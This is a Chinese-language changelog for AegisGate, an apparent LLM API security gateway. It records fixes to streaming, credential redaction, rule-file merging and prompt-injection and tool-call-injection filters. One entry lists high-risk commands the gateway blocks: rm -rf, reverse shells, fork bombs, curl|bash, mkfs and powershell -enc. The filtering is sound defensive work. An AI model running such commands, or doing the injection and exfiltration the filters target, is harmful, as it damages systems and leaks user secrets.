  - tool_call_guard 各类命中新增 DEBUG 日志，打印匹配的工具名、pattern、具体文本

- **[Critical] SSE 流式 holdback 分隔符泄露导致客户端 JSON 解析失败**
  - content 事件被 hold back 时，SSE 空行分隔符直接 yield 给客户端，导致事件顺序错乱
  - `response.completed` 在剩余 text delta 之前到达，且 flush 的 pending 事件之间缺少分隔符
  - 客户端收到破损 SSE 流 → `Unexpected end of JSON input`
  - 修复：`_suppress_next_separator` 标志位抑制被 hold back 事件的分隔符，释放时补上 `b"\n"`
  - chat completions 和 responses 两条流式路径均已修复

- **[Critical] 被阻断的 tool call `function.arguments` 非法 JSON**
  - `_patch_chat_tool_call` 将 `arguments` 设为裸中文占位符（非 JSON），客户端解析失败
  - 修复：改为 `json.dumps({"_blocked": "【AegisGate已处理危险疑似片段】"})`

- **日志 `info_log_sanitized` 泄露原始危险 tool call 内容**
  - `_extract_chat_output_text` 生成 tool call 摘要时未检测危险性
  - 修复：先检查 `_looks_executable_payload_dangerous`，危险内容用占位符替代

### Security

- **HTTP 走私检测正则线性化（P1 ReDoS）**
  - `te_te` 改为逗号唯一切分，`cl_te` / `te_cl` 两侧空白收窄为水平空白，消除量词与换行类重叠。检测面保留数字后尾随空格、头名前缩进、以及 5 行以上空行
  - 三处规则源同步：YAML 的 anomaly / sanitizer / force_block 三段、`security_rules.py` 代码默认（含此前缺失的 anomaly 走私 5 条）、以及 v2 代理硬编码 `_DEFAULT_DANGEROUS_COMMAND_PATTERNS`
  - 本轮不加扫描窗口或 16KB 截断（那会在签名前填充即可绕过）；有界扫描与 v2 现有截断策略收敛到后续规则引擎工作

- **合并两份分叉的 `security_filters.yaml`（P0）**
  - 此前 `config/security_filters.yaml` 与 `aegisgate/policies/rules/security_filters.yaml` 都在版本控制内，且内容已经分叉。Docker 部署把 `./config` 挂载覆盖到包内规则目录（`AEGIS_SECURITY_RULES_PATH` 指向那里），裸机部署读包内那份，于是同一条安全修复只落到其中一份，两种部署加载了**不同的安全规则**
  - 以严格的那份为准合并，包内副本随之变化：`action_map.injection_detector.tool_call_injection` `review` → `block`，`tool_call_injection` severity `6` → `9`，`non_reducible_categories` 增加 `obfuscated` 与 `tool_call_injection`
  - 同一次合并中，`action_map.tool_call_guard.dangerous_param` 由 `block` 改为 `review`。这不是新的放宽，而是补上一个早就定下、却只落到 config 副本的调整（见下方本节 `### Fixed` →「tool_call_guard 对编码工具参数的误拦截」中「`dangerous_param` action 从 `block` 降为 `review`」）。`aegisgate/config/security_rules.py` 的内置默认值同步改为 `review`，避免 YAML 缺失时行为翻转
  - `config/security_filters.yaml` 移出版本控制并加入 `.gitignore`，改由 `init_config` 在首次启动时从镜像内的只读模板生成。唯一事实来源是 `aegisgate/policies/rules/security_filters.yaml`
  - 新增 `test_config_rules_copy_matches_package_copy` 守卫：一旦 `config/` 下重新出现一份副本且与包内不一致，测试失败

  **升级动作（必读）**

  1. **Docker 必须重建镜像，不能只重启。** 补写规则的模板来自镜像内的 `/app/bootstrap/rules`（由 `Dockerfile` 烘焙）。`git pull` 会删掉宿主机上的 `config/security_filters.yaml`，若只执行 `docker compose up -d`，`init_config` 会用**旧镜像里的旧规则**补写，`tool_call_injection` 会被静默降回 `review`。正确步骤：`git pull && docker compose build aegisgate && docker compose up -d`
     - **这一步做错不会自愈**：`init_config` 只在文件缺失或为空时写入，从不覆盖已存在的文件，所以事后再补 `build` 也不会把旧规则纠正回来。一旦踩中，需 `rm config/security_filters.yaml` 后重启，让新镜像重新生成。
     - 起服务后建议验证一次：`docker compose exec aegisgate grep -n 'tool_call_injection' /app/aegisgate/policies/rules/security_filters.yaml`，确认 `action_map` 下是 `block` 而非 `review`
  2. **用 Web UI 改过规则的实例，`git pull` 会被 git 中止**（本地已修改的文件被上游删除）。先 `cp config/security_filters.yaml /tmp/rules.bak`，再 `git checkout -- config/security_filters.yaml && git pull`，然后把自定义项手工并回 `aegisgate/policies/rules/security_filters.yaml`
  3. **裸机部署的拦截行为会收紧**：`tool_call_injection` 变为强制拦截且不再被「研究/教学/引用」上下文降分，`obfuscated` 同样不再可降分。若上游会正常回传工具调用的文本表示，按 [config/README.md](config/README.md) 的说明放宽

- **请求侧脱敏覆盖修复（P0）**
  - base64 二进制启发式不再豁免高置信凭据：PEM 私钥、长 JWT、`sk-`/`AKIA`/`ghp_`/`xox`/`xprv` 等即使整段像 base64 也会被脱敏（此前 ≥256 字符且 base64 字符占比 >92% 的字符串被整段跳过，实测 PEM 私钥与 481 字符 JWT 均未脱敏）。凭据探测覆盖**整个字符串**而非固定前缀：此前只看前 4096 字符，用 4KB base64 前缀垫一下就能让其后的密钥被整段跳过；改为 `str.find` 定位 + 定点匹配后，12MB 媒体的探测开销约 35ms
  - `PRIVATE_KEY_PEM` 规则修正：此前 `-----BEGIN RSA PRIVATE KEY-----` 等带标签的常见形态不匹配；现覆盖全部标签形态，并在 `END` 标记存在时脱敏整个 PEM 块（而不仅是首行）。块内间隔使用 `(?:[^-]|-(?!----))` 而非 `[\s\S]`，无法越过下一段 `-----`，因此没有 END 标记的头部会立即失配而不是探测 16384 个偏移——1MB 的 BEGIN 头部洪水从 ~6.2s 降到 ~8ms（正则本身），规则整体保持线性
  - 通用代理子路径（`/v1/embeddings`、`/v1/rerank` 等）接入保形脱敏：此前流水线只对展平文本打分，转发的仍是原始 payload。转发路径与 `RedactionFilter` 共用同一条路由判据（`is_low_false_positive_route`），因此通用路由跑**完整**规则集——否则 EMAIL/手机/身份证/银行卡会被打分却仍以明文转发
  - Responses `instructions`（系统提示词）与三条路由的工具定义（`tools` 与旧版 `functions` 的 `description`、`parameters` 默认值/枚举值）纳入脱敏；工具名、tool call 关联 id、媒体定位符仍原样转发
  - 工具定义脱敏移到 tools 缓存回填**之后**：缓存与 passthrough 构造器共用，passthrough 回合按设计缓存原始 tools，此前只在写缓存前脱敏，导致同一 conversation 的后续「已过滤」请求回填时把原文转发出去
  - 脱敏过滤器纳入 `_SECURITY_CRITICAL_FILTER_NAMES`：过滤器异常时一律 fail-closed，不再受 `AEGIS_STORAGE_FAILURE_ACTION=forward` 影响而转发半脱敏内容；映射持久化失败仍遵循该开关，降级为「已脱敏但不可还原」并打审计标记 `redaction_mapping_persist_failed`
  - 通用代理的结构遍历加了嵌套深度上限（超限按 `payload_depth_shape_violation` 返回 400，而不是 `RecursionError` 500）与脱敏命中行数上限；`_preserves_json_shape` 改为短路比较，不再为两棵树各物化一份逐节点签名

## [Previous]

> **历史记录（仅供追溯）**：以下条目描述的是当时的实现，其中部分行为已被后续提交推翻，请勿当作当前规格使用。已知与当前实现不符的条目已就地标注。**当前行为一律以 [README.md](README.md) / [README_zh.md](README_zh.md) 与代码为准。**

### Breaking Changes

- **yes/no 确认放行流程已永久移除**
  - 所有危险内容统一走自动遮挡/分割处理，不再支持手动放行
  - `YES_WORDS` 已清空，`parse_confirmation_decision("yes")` 返回 `"unknown"`
  - `confirmation_template` 改为纯通知模板（拦截原因 + 处理方式 + 事件编号），不含 yes/no 选项
  - `AEGIS_REQUIRE_CONFIRMATION_ON_BLOCK` 已废弃，无论值为何均等同 `false`
  - 发送 `yes cfm-xxx--act-yyy` 将返回 `⚠️ [AegisGate] 放行功能已禁用` 提示
  - 处理策略：无风险→直接透传；轻度危险→每3字符 `-` 分割；重度危险/指令→替换为 `【AegisGate已处理危险疑似片段】`；垃圾内容→替换为 `[AegisGate:spam-content-removed]`

### Added

- **垃圾内容噪声检测（`spam_noise` 信号）**
  - 新增 3 类 spam 模式：赌博（`彩神争霸`/`大发快三`/`北京赛车` 等 18 关键词）、色情（`毛片`/`无码`/`一级特黄` 等 14 关键词）、平台推广（`菲律宾申博`/`娱乐平台注册` 等 8 关键词）
  - 同一消息命中 >=2 个不同类别时触发 `spam_noise` 信号 → action: `block`，不可被讨论上下文缓解
  - 已加入 `non_reducible_categories`，防止误判为"研究讨论"而被降权

- **结构化 tool call 参数安全扫描**
  - 新增 `InternalResponse.tool_call_content` 属性，自动提取 OpenAI `function.arguments` 和 Anthropic `tool_use.input`
  - `injection_detector` 和 `output_sanitizer` 的响应管道同时扫描 `output_text` + `tool_call_content`
  - 对 `choice`/`msg`/`tc`/`func` 等嵌套字段做全链路 `isinstance` 防御，防止上游返回 `null`/非 dict 时崩溃

- **增强 spam + tool injection 组合检测**
  - `tool_call_with_spam` / `spam_with_tool_call` 的 tool call 匹配部分新增 `functions\.` 命名空间（覆盖 `functions.ls` 等变体）
  - 新增独立规则 `to_eq_functions`：检测 `to=functions.xxx` 格式的伪造函数调用
  - 匹配距离从 30 字符扩展到 60 字符

- **消息级多脚本多样性检测**
  - 当同一消息出现 >=3 种非常见 Unicode 脚本（如亚美尼亚文+古吉拉特文+格鲁吉亚文）时触发 `obfuscated` 信号
  - 常见脚本（Latin/CJK/Hiragana/Katakana/Hangul/Fullwidth/Digit）不计入

- **处理后内容 INFO 级别日志**
  - 新增 `info_log_sanitized()` 函数（`debug_excerpt.py`），在 INFO 级别记录遮挡/分割后的内容摘要
  - 覆盖所有 auto-sanitize 路径：chat completions / responses endpoint / chat stream / responses stream / generic proxy / generic stream / request blocked
  - 默认截断 800 字符，可通过 `AEGIS_DEBUG_EXCERPT_MAX_LEN` 环境变量调整

### Fixed

- **[Critical] `tool_call_content` 属性在上游返回 `tool_calls: null` 时崩溃**
  - `msg.get("tool_calls", [])` 在值为 `null` 时返回 `None` 而非 `[]`，导致 `for tc in None` 抛出 `TypeError: 'NoneType' object is not iterable`
  - 已修复：使用 `msg.get("tool_calls") or []` 并对所有嵌套字段添加 `isinstance` 防御

- **[Critical] 过滤器 sanitize 管道未真正修改响应文本**
  - `PostRestoreGuard`：sanitize 模式下计算了 masked 文本，但未回写 `resp.output_text`，导致恢复后的密钥/token 原样泄露。
  - `OutputSanitizer`：sanitize 模式下计算了 cleaned 文本，但未回写 `resp.output_text`，导致危险 markup/URI/命令片段原样返回。
  - 已修复：两个过滤器现在在 sanitize 路径正确回写处理后的文本。

- **[Critical] 确认放行后释放未经任何 sanitize 的原文**
  - 用户确认放行（`yes cfm-xxx`）后，网关重新执行请求但直接恢复上游原文，绕过了所有过滤器的 sanitize 结果。
  - 已修复：确认放行路径现在对 block/sanitize 级响应做 hit-fragment 变形后再返回（纵深防御）。

- **disposition="sanitize" 错误触发确认流程**
  - `_needs_confirmation()` 将 `sanitize` 与 `block` 等同处理，导致已就地清洗完成的响应仍需用户确认。
  - 已修复：仅 `block` 触发确认流程，`sanitize` 直接返回修改后的响应。

- **generic proxy 路径 sanitize 结果丢失**
  - generic proxy 在 `sanitize` disposition 时跳过了过滤器已处理的文本，返回未修改的上游原文。
  - 已修复：新增 `disposition == "sanitize"` 提前返回分支。

### Added

- **可配置拦截行为：`AEGIS_REQUIRE_CONFIRMATION_ON_BLOCK`（现已废弃）**
  - 原本支持 `true` 走确认流程，现已永久禁用，所有路径统一自动遮挡/分割
  - `_sanitize_hit_fragments()` 辅助函数保留，作为自动遮挡的核心实现

- **极度危险指令完全移除（分级变形策略）**
  - 匹配高危模式（`rm -rf`、SQL 注入、反弹 shell、fork bomb、`curl|bash`、`dd if=of=`、`mkfs`、`powershell -enc` 等）的片段被替换为 `【AegisGate已处理危险疑似片段】`，原文**不会出现在返回中**（条数随 `security_filters.yaml` 变动，不再在文档中固化具体数字）
  - 一般危险片段仍使用 chunked-hyphen 分词变形
  - 模式来源：`anomaly_detector.command_patterns` + `sanitizer.force_block_command_patterns` + `privilege_guard.blocked_patterns` + 硬编码高危 shell 命令（13 条）

- **语义模块（TF-IDF 资产 + 可选语义复核）**
  - 仓库包含轻量 TF-IDF + LogisticRegression 模型文件与训练脚本（离线实验/维护用）：`aegisgate/models/tfidf/*`、`scripts/train_tfidf.py`
  - 网关主链路语义复核（可选）：
    - 开关：`AEGIS_ENABLE_SEMANTIC_MODULE`（默认 `true`）
    - 灰区门控：仅当风险评分落在 `(AEGIS_SEMANTIC_GRAY_LOW, AEGIS_SEMANTIC_GRAY_HIGH)` 才触发
    - 执行方式：调用 `AEGIS_SEMANTIC_SERVICE_URL` 指向的语义服务；URL 为空时仅灰区触发记录 `semantic_service_unconfigured` 并降级（不做语义风险抬升）
  - 新增可选依赖组：`pip install ".[semantic]"`（scikit-learn、jieba、joblib）

### Security

- **安全阈值全面调低（语义化检测 + 减少误杀）**
  - **默认安全级别改为 `medium`**：大部分"可能危险"指令不拦截，仅高危 + 脱敏
  - `injection_detector` 评分模型：`nonlinear_k` 2.2→2.0，`allow` 0.35→0.40，`review` 0.70→0.75
  - `injection_detector` 信号严重度：`direct` 7→5，`html_markdown` 4→3，`remote_content` 7→5，`remote_content_instruction` 8→6，`indirect_injection` 8→6，`typoglycemia` 5→4，`unicode_invisible` 5→4
  - `privilege_guard` 风险地板：request 0.75→0.65，response 0.70→0.60
  - `anomaly_detector` 重复阈值：ratio 0.45→0.55，max_run_length 50→80，repeated_line 28→40
  - `anomaly_detector` 评分模型：`nonlinear_k` 2.2→2.0，`allow` 0.35→0.40，`review` 0.70→0.75
  - `rag_poison_guard` 风险分：ingestion 0.88→0.80，retrieval 0.78→0.70，propagation 0.82→0.75
  - 安全级别乘数：medium（阈值×1.30，地板×0.85），low（阈值×1.60，地板×0.70）
  - **保持 disposition=block 强制拦截**：system_exfil（10）、obfuscated（9）、unicode_bidi（10）在任何安全级别下都被拦截
  - `leak_check` 从 `block` 改为 `review`：Agent 工作指令提到 "system prompt"/"write_file" 不再被拦截

- **此前已修复的安全过滤问题（保留记录）**
  - `privilege_guard`：精确化中英文模式——"读取配置文件"、"show token usage" 不再误杀
  - `output_sanitizer`：移除 `docker ps/images/logs` 等只读诊断命令的强制拦截
  - `request_sanitizer`：`rule_bypass` 动作从 `block` 改为 `review`

- **[Critical] 修复 action=block 在 low 级别下失效的问题**
  - `security_level=low` 时 risk_threshold 被 cap 到 1.0，导致 `injection_detector`（system_exfil/obfuscated/unicode_bidi）和 `privilege_guard` 的 block action 仅提升 risk=0.95 但无法达到阈值——真正的高危指令被放行。
  - **修复**：所有 action=block 的过滤器现在直接设置 `disposition=block`，绕过 risk_threshold 限制，确保高危指令在任何安全级别下都被拦截。
  - 涉及：`injection_detector`（区分 request/response phase）、`privilege_guard`（request + response）。

### Changed

- **默认安全级别改为 `medium`**：宽松模式，大部分"可能危险"指令不拦截，仅高危 + 脱敏；高危指令（系统提示泄露、编码攻击、凭据泄露）仍通过 disposition=block 强制拦截。语义复核开关（`AEGIS_ENABLE_SEMANTIC_MODULE`，灰区门控）默认开启；未配置语义服务 URL 时仅在灰区触发降级记录，不做语义风险抬升。
- **`AEGIS_ENABLE_THREAD_OFFLOAD` 默认保持为 `false`**：当前 Store I/O 与过滤管道已通过独立执行器 offload；该开关主要作为兼容字段保留。（**已过期**：该配置项此后已被删除，见 Unreleased 的「删除无效配置 `AEGIS_ENABLE_THREAD_OFFLOAD`」。）
- **`confirmation_ttl_seconds` 从 300s 增加到 600s**：给用户更充裕的时间做 yes/no 决策。
  - > **已过期**：yes/no 确认流程已整体移除，该配置项已无运行期消费者。
- **Stale executing 状态自动恢复**：prune 后台任务每 60s 自动将卡在 `executing` 超过 120s 的确认记录恢复为 `pending`，不再依赖下次请求触发。涉及 SQLite/Redis/PostgreSQL 三个存储后端。

### Previous Security

- **[Critical] 真正的加密存储**：脱敏映射改用 Fernet (AES-128-CBC+HMAC) 加密，替代原有的 base64 编码。密钥自动生成并持久化到 `config/aegis_fernet.key`（权限 0600）。支持 `AEGIS_ENCRYPTION_KEY` 环境变量显式指定。向后兼容旧 base64 数据。
- **[Critical] Gateway Key 自动生成**：`AEGIS_GATEWAY_KEY` 留空时首次启动自动生成 32 字符 `secrets.token_urlsafe` 密钥，持久化到 `config/aegis_gateway.key`（权限 0600）。所有管理端点使用 `hmac.compare_digest` 常量时间比较。
- **管理端点全面鉴权**：register/lookup/add/remove/unregister 端点均需要 `gateway_key` 匹配配置值，且仅允许内网 IP 访问。
- **管理端点速率限制**：新增 `AEGIS_ADMIN_RATE_LIMIT_PER_MINUTE`（默认 30），按 IP 限流。
- **可信代理处理**：新增 `AEGIS_TRUSTED_PROXY_IPS`（支持 CIDR），仅从配置的代理 IP 信任 X-Forwarded-For。默认不信任任何 XFF。
- **v2 SSRF 防护**：新增 `AEGIS_V2_BLOCK_INTERNAL_TARGETS`（默认 true），阻止 v2 代理请求到 RFC1918、loopback、link-local、云元数据端点。
- **请求管道超时改为阻断**：新增 `AEGIS_REQUEST_PIPELINE_TIMEOUT_ACTION`（默认 `block`），请求过滤超时时默认阻断而非放行未过滤内容。
- **Token 熵增强**：网关 token 从 10 字符增至 24 字符（约 144 位熵）；确认动作绑定 token 从 40 位增至 64 位熵。
- **错误信息脱敏**：阻断响应不再暴露内部异常堆栈信息。
- **正则规则修复**：修复 `security_rules.py` 中约 30 个双转义正则表达式（PII 检测、注入检测、输出清洗），此前这些规则因 `\\b` 等模式无法正确匹配。
- **依赖补全**：`pyproject.toml` 新增 `cryptography>=41.0.0`。

### Changed

- **文档口径与当前实现同步（CLIProxyAPI 接入与边界说明）**
  - `README.md`：补充 `v1` 默认上游直连模式（`AEGIS_UPSTREAM_BASE_URL`）与 token 模式并行说明；明确 `v2` 需走 token 路径的安全边界。
  - `README.md`：修正 `AEGIS_V2_RESPONSE_FILTER_BYPASS_HOSTS` 含义，仅用于响应过滤跳过，不是目标主机访问白名单。
  - `config/README.md`：更新 `gw_tokens.json` 默认持久化路径与 `config/.env` 可选行为说明。
  - `CLIPROXY-QUICKSTART.md` / `OTHER_TERMINAL_CLIENTS_USAGE.md`：同步 Caddy 对公网 `__gw__` 管理端点阻断策略、流式与长上下文建议参数、直连/Token 双接入方式。

- **部署默认行为调整：默认不启用 Caddy / CLIProxyAPI**
  - `docker-compose.yml` 改为基础栈，仅启动 `aegisgate`。
  - 新增 `docker-compose.cliproxy.yml` 作为按需叠加文件，显式启用 `caddy + cli-proxy-api` 与 CLIProxy 代理优化参数。
  - > **已过期**：该叠加文件已在后续版本移除，仓库当前只有 `docker-compose.yml`。Caddy 需自行部署，参考 [Caddyfile.example](Caddyfile.example) 与 `scripts/caddy-entrypoint.sh`。

### Fixed

- **[Critical] 网关卡死：`_flatten_text` 无法处理 Responses API 的 `function_call` 类型输出**
  - `gpt-5.3-codex` 等模型在 `output` 中返回 `function_call`/`computer_call`/`bash` 类型 item 时，`_flatten_text` 返回空字符串，导致 `_extract_responses_output_text` / `_extract_chat_output_text` 回退到 `json.dumps(upstream_body)`。
  - 上游响应 body 包含完整 `instructions` 字段（Codex CLI 系统提示词，可达 40k+ 字符），被当作"模型输出文本"传给全部响应过滤器，导致过滤器在巨大文本上执行正则、循环等 CPU 密集操作。
  - **修复**：`_flatten_text` 新增对 `function_call`/`computer_call`/`bash` 类型的简短摘要生成，永远不再产生空字符串迫使调用方 fallback。
  - **修复**：`_extract_responses_output_text` 与 `_extract_chat_output_text` 安全回退改为仅提取 `status`/`error` 字段的短字符串，**不再** `json.dumps` 整个 body。

- **[Critical] 网关卡死：过滤管道同步执行阻塞 event loop**
  - 过滤管道（request/response）当前始终在独立线程池执行（不会在 event loop 同步运行）。
  - `AEGIS_FILTER_PIPELINE_TIMEOUT_S`（默认 `90.0`）用于限制过滤管道最大执行时间；设为 `0` 表示不限制。
  - 请求侧超时动作由 `AEGIS_REQUEST_PIPELINE_TIMEOUT_ACTION` 控制：`block`（默认）或 `pass`。
  - 响应侧超时：固定 `block` 并返回简短超时提示文本。

### Added

- **Pipeline 逐过滤器耗时日志**
  - `pipeline.py` 现在对每个过滤器记录执行耗时（`filter_done phase=... filter=... elapsed_s=...`）。
  - 耗时超过 1 秒的过滤器会升级为 **WARNING** 级别（`slow_filter`），方便快速定位性能瓶颈。

- **调试日志：原文摘要长度可配置与诊断**
  - 新增环境变量 `AEGIS_DEBUG_EXCERPT_MAX_LEN`：覆盖默认截断长度（默认 500 字符）。设为 `0` 表示不截断，在 DEBUG 下打印完整 request/response 原文（日志会很长，建议仅在排查问题时临时开启）。
  - `debug_excerpt` 支持 `max_len <= 0` 表示不截断。
  - 每次 `debug_log_original` 调用会多打一条诊断日志：`debug_excerpt label=... AEGIS_DEBUG_EXCERPT_MAX_LEN=... max_len_used=... original_len=... excerpt_len=... truncated=...`，便于排查「为何仍被截断」。
  - 在 `response_before_filters` 调用前增加 `response_before_filters (chat)|(responses) input_len=... request_id=...` 日志，便于确认传入的响应文本长度。

---

## 使用说明（历史）

> 本节是随「修复卡死」变更一起写下的操作说明，保留在此仅供追溯。**当前的配置说明请看 [README.md](README.md) 的 Configuration 章节、[README_zh.md](README_zh.md) §5 与 [config/.env.example](config/.env.example)。**

### 修复卡死问题后的配置项

| 环境变量 | 默认值 | 说明 |
|---|---|---|
| `AEGIS_FILTER_PIPELINE_TIMEOUT_S` | `90.0` | 过滤管道最大执行时间（秒）；请求侧按 `AEGIS_REQUEST_PIPELINE_TIMEOUT_ACTION` 处理，响应侧固定拦截；`0` 表示不限制 |
| `AEGIS_REQUEST_PIPELINE_TIMEOUT_ACTION` | `block` | 请求过滤管道超时动作：`block`（安全默认）或 `pass`（兼容旧行为） |
| `AEGIS_ENABLE_THREAD_OFFLOAD` | `false` | **[已删除]** 该字段从未接线，已在 Unreleased 的「删除无效配置」条目中移除；旧 `.env` 里的残留键不会导致启动失败 |
| `AEGIS_REQUIRE_CONFIRMATION_ON_BLOCK` | `false` | **[已废弃]** 放行确认流程已移除，无论值为何均自动遮挡/分割后返回 |

### 调试日志配置

> **以下两条已过期**：`AEGIS_DEBUG_EXCERPT_MAX_LEN=0` 不再关闭截断——出于防误配泄漏原文的考虑，`debug_excerpt.py::_resolve_max_len()` 现在只接受正整数，`0` 与负数一律回落到调用方默认值（原文摘要 500 字符，处理后内容 800 字符）。配套的 `debug_excerpt label=...` 诊断日志也已移除。

- **放宽摘要长度**：设置正整数，例如 `AEGIS_DEBUG_EXCERPT_MAX_LEN=20000`（Docker 需在 compose 的 `environment` 中配置并重启容器）。这是目前唯一生效的调节方式。
- ~~**完整打印 request/response 原文**：设置 `AEGIS_DEBUG_EXCERPT_MAX_LEN=0`。~~ 已失效，见上方说明。
- ~~若设置后仍看到截断，请查看 `debug_excerpt` 诊断行。~~ 该诊断日志已移除。
- 打印请求体本身仍需 `AEGIS_LOG_LEVEL=debug` 且 `AEGIS_LOG_FULL_REQUEST_BODY=true`，仅建议在受控环境短时开启。
